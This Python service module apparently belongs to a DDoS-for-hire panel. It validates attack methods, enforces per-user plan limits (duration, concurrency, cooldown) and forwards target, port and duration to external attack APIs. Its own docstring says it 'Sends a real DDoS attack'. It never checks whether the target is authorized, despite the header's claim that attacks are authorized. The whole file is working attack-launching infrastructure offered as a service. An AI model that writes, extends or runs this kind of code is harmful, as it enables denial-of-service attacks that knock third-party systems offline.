"""
services/attack_service.py
Orchestrates the creation and execution of an authorized Attack.

Flow:
  1. Validate method (existence, enabled, layer, type)
  2. Create Attack object with status="pending"
  3. Save to AttackRepository
  4. Execute according to method.type:
       "http"      -> RequestService.execute_attack()
       "ssh"       -> SSHService.execute_attack()
       "simulated" -> register only
  5. Update Attack status with the result
  6. Register Ongoing with final status
  7. Save Log (without api_key)

api_key is obtained internally from MethodService — never logged or printed.
"""
import requests

from models.attack import Attack
from models.ongoing import Ongoing
from models.log import Log
from models.methods import Method
from services.method_service import MethodService
from services.request_service import RequestService
from services.ssh_service import SSHService
from repositories.attack_repository import AttackRepository
from repositories.ongoing_repository import OngoingRepository
from repositories.log_repository import LogRepository
from repositories.user_repository import UserRepository
from datetime import datetime, timezone

class AttackService:

    def __init__(self, method_service: MethodService):
        self._methods = method_service
        self._attack_repo = AttackRepository()
        self._ongoing_repo = OngoingRepository()
        self._log_repo = LogRepository()
        self._user_repo = UserRepository()
        self._http = RequestService()
        self._ssh = SSHService()

    def create(
        self,
        name_method: str,
        target: str,
        port: int | None,
        time: int | None,
        user_id: int | None = None,
        credentials: dict | None = None
    ) -> tuple[Attack | None, str | None]:

        # 1. Validate method
        ok, error_msg = self._methods.validate(name_method)
        if not ok:
            return None, error_msg

        method = self._methods.get_method(name_method)
        resolved_port = port if port is not None else method.default_port
        resolved_time = time if time is not None else method.default_time

        # 2. Plan Validations
        if user_id is not None:
            user = self._user_repo.find_by_id(user_id)
            if user:
                # Max time validation
                if resolved_time > user.max_time:
                    return None, f"Requested time ({resolved_time}s) exceeds your max allowed time ({user.max_time}s)."
                
                # Concurrent attacks validation
                active_attacks = self._ongoing_repo.count_by_user(user_id)
                if active_attacks >= user.max_conn:
                    return None, f"You have reached your concurrent attack limit ({user.max_conn})."

                # Cooldown validation
                last_attack = self._attack_repo.get_last_attack(user_id)
                if last_attack and last_attack.created_at and user.cooldown > 0:
                    try:
                        last_created = datetime.strptime(last_attack.created_at, "%Y-%m-%d %H:%M:%S")
                        elapsed = (datetime.now(timezone.utc).replace(tzinfo=None) - last_created).total_seconds()
                        if elapsed < user.cooldown:
                            remaining = int(user.cooldown - elapsed)
                            return None, f"You must wait {remaining}s before launching another attack."
                    except Exception as e:
                        print(f"[WARN] Cooldown parse error: {e}")

        # 3. Create and save Attack with initial status
        attack = Attack(
            user_id=user_id,
            name_method=name_method,
            target=target,
            port=resolved_port,
            time=resolved_time,
            layer=method.layer,
            status="pending"
        )
        attack.id = self._attack_repo.save(attack)

        # 3. Execute according to method type
        result = self._execute(method, attack, credentials)

        # 4. Update Attack status
        attack.status = result["status"]
        self._attack_repo.update_status(attack.id, attack.status)

        # 5. Register Ongoing with final status
        ongoing = Ongoing(
            user_id=user_id,
            attack_id=attack.id,
            name_method=name_method,
            target=target,
            port=resolved_port,
            time=resolved_time,
            layer=method.layer,
            status=attack.status
        )
        self._ongoing_repo.save(ongoing)

        # 6. Save Log (without api_key)
        log = Log(
            user_id=user_id,
            action=f"attack:{name_method}",
            target=target,
            status=attack.status,
            message=(
                f"type={method.type} port={resolved_port} "
                f"layer={method.layer} time={resolved_time}s "
                f"result={result['message']}"
            )
        )
        self._log_repo.save(log)

        return attack, None

    def _execute(self, method: Method, attack: Attack, credentials=None) -> dict:
        if method.type == "http":
            api_base_url, api_key = self._methods.get_api_data(method.name_method)
            return self._http.execute_attack(method, attack, api_base_url, api_key)
        if method.type == "ssh":
            return self._ssh.execute_attack(method, attack, credentials)

        if method.type == "ddos":
            return self._send_ddos_attack(method, attack)

        if method.type == "mix":
            # Execute each sub-method
            results = []
            for sub_name in method.sub_methods:
                # Get the sub-method (must exist in the same MethodService)
                sub_method = self._methods.get_method(sub_name)
                if not sub_method:
                    results.append({"sub_method": sub_name, "status": "error", "message": "Sub-method not found"})
                    continue

                # Use the same target, port, time and flags (can be overridden if desired)
                sub_attack = Attack(
                    user_id=attack.user_id,
                    name_method=sub_name,
                    target=attack.target,
                    port=attack.port,
                    time=attack.time,
                    layer=sub_method.layer,
                    status="pending"
                )
                # Use the sub-method to send the actual api_name and flags to the API
                result = self._send_ddos_attack(sub_method, sub_attack)
                results.append({
                    "sub_method": sub_name,
                    "status": result["status"],
                    "message": result["message"]
                })

            # Summary
            all_ok = all(r["status"] == "completed" for r in results)
            status = "completed" if all_ok else "partial_error"
            msg = "; ".join([f"{r['sub_method']}: {r['status']}" for r in results])
            return {"status": status, "message": msg}

        # simulated or unknown
        return {"status": "completed", "message": "simulated"}

    def _send_ddos_attack(self, method: Method, attack: Attack) -> dict:
        """Sends a real DDoS attack (code extracted from ddos)"""
        api, api_key = self._methods.get_api_data(method.name_method)
        
        # GET path APIs might not use an api_key variable if the key is embedded in the URL
        if not api or (method.api_format != "get_path" and not api_key):
            return {"status": "error", "message": "api (and api_key if json_post) required in .env"}

        flags = method.flags.copy() if method.flags else {}
        clean_flags = {k: v for k, v in flags.items() if v is not None and v != 0 and v != ""}

        if method.api_format == "get_path":
            # GET path: credentials and params are embedded in the URL as placeholders
            # .env example: API3_URL=http://api.com?key=X&host={target}&port={port}&time={time}&method={method}
            try:
                # Base kwargs use our internal field names
                format_kwargs = {
                    "target": attack.target,
                    "port": attack.port,
                    "time": attack.time,
                    "method": method.api_name
                }
                # Apply param_map: add alias keys for APIs that expect different placeholder names
                # e.g. param_map={"ip": "target", "time_duration": "time"} lets {ip} resolve to attack.target
                for url_key, internal_key in method.param_map.items():
                    if internal_key in format_kwargs:
                        format_kwargs[url_key] = format_kwargs[internal_key]

                formatted_url = api.format(**format_kwargs)
                for k, v in clean_flags.items():
                    formatted_url += f"&{k}={v}"

                response = requests.get(formatted_url, timeout=10)
                if response.status_code == 200:
                    return {"status": "completed", "message": "Attack sent"}
                else:
                    # Remove the API key from the response text to avoid leaking it in logs/console
                    text_safe = response.text
                    if api_key:
                        text_safe = text_safe.replace(api_key, "***REDACTED***")
                    return {"status": "error", "message": f"API error: {text_safe}"}
            except KeyError as e:
                return {"status": "error", "message": f"URL missing placeholder: {str(e)}"}
            except Exception as e:
                return {"status": "error", "message": str(e)}

        else:
            # JSON POST: credentials go in headers, params in the JSON body
            payload = {
                "target": attack.target,
                "port": attack.port,
                "method": method.api_name,
                "duration": attack.time,
                "flags": clean_flags
            }
            headers = {
                "X-API-Key": api_key,
                "Content-Type": "application/json"
            }
            try:
                response = requests.post(api, json=payload, headers=headers, timeout=10)
                if response.status_code == 200:
                    return {"status": "completed", "message": "Attack sent"}
                else:
                    return {"status": "error", "message": f"API error: {response.text}"}
            except Exception as e:
                return {"status": "error", "message": str(e)}

    def list_attacks(self, user_id: int | None = None) -> list:
        if user_id is not None:
            return self._attack_repo.find_by_user(user_id)
        return self._attack_repo.find_all()
